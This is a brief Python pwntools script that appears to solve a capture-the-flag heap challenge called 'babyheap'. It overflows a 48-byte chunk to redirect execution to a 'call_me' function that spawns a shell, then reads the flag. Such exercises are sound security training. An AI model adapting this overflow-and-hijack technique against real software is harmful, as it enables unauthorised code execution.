from pwn import *
import re

elf = ELF('babyheap')
io = elf.process()

# handles setregid() and execve()
call_me = elf.symbols['call_me']

# malloc(35) so 35 + 8 = 43 which rounds to 48
payload = b"A" * 48
payload += p32(call_me)

io.sendlineafter(b"y/n:", b"y")
io.sendlineafter(b"name:",payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
